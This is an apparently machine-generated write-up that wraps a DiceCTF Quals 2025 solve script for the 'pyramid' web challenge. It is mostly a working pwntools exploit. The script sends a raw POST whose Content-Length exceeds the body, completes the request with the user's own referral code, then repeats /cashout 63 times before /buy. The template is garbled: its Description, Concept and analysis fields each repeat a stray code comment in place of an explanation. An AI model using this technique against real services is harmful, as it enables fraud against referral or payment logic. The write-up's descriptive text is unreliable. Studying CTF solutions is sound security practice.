# solve2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-38756C4676BCDA99`
> Repository: dicegang/dicectf-quals-2025-challenges
> Original path: web/pyramid/solve2.py
> Source: https://github.com/dicegang/dicectf-quals-2025-challenges/blob/0dc2f550a9c7666f11c4fa85efb313292dd518df/web/pyramid/solve2.py
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Dicectf Quals 2025 Challenges
**Difficulty:** 

## Description

r = remote('localhost', 3000) # 'http://localhost:3000/code',

## Concept

r = remote('localhost', 3000) # 'http://localhost:3000/code',

## Objective

Use the documented solve2 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve2
- web_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

r = remote('localhost', 3000) # 'http://localhost:3000/code',

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve2

Run the documented solve2 script with challenge-specific values.

```python
import re
import requests
from pwn import *

context.log_level = 'debug'

request = b'\r\n'.join([
    b'POST /new HTTP/1.1',
    b'Host: pyramid.dicec.tf',
    b'Content-Type: text/plain',
    b'Content-Length: 60',
    b'',
    b'refer='
])

r = remote('pyramid.dicec.tf', 443, ssl=True)
# r = remote('localhost', 3000)
r.send(request)

data = r.recv(1024)
header = data.split(b'\r\n')[2]
cookie = re.findall(r'token=(.*)', header.decode('utf-8'))[0]

code = requests.get(
    'https://pyramid.dicec.tf/code',
    # 'http://localhost:3000/code',
    cookies={'token': cookie},
).text
code = re.findall(r'(.*)', code)[0]
r.send((code.encode('utf-8') + b'&name=a').ljust(54, b'a'))
r.close()

s = requests.Session()
s.post(
    'https://pyramid.dicec.tf/new',
    data={
        'name': 'pepega',
        'refer': code,
    },
)

for _ in range(63):
    r = requests.get(
        'https://pyramid.dicec.tf/cashout',
        cookies={'token': cookie},
    )
    print(r.text)

r = requests.get(
    'https://pyramid.dicec.tf/buy',
    cookies={'token': cookie},
)
print(r.text)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `dicegang/dicectf-quals-2025-challenges`
- Path: `web/pyramid/solve2.py`
- Commit: `0dc2f550a9c7666f11c4fa85efb313292dd518df`
- URL: https://github.com/dicegang/dicectf-quals-2025-challenges/blob/0dc2f550a9c7666f11c4fa85efb313292dd518df/web/pyramid/solve2.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
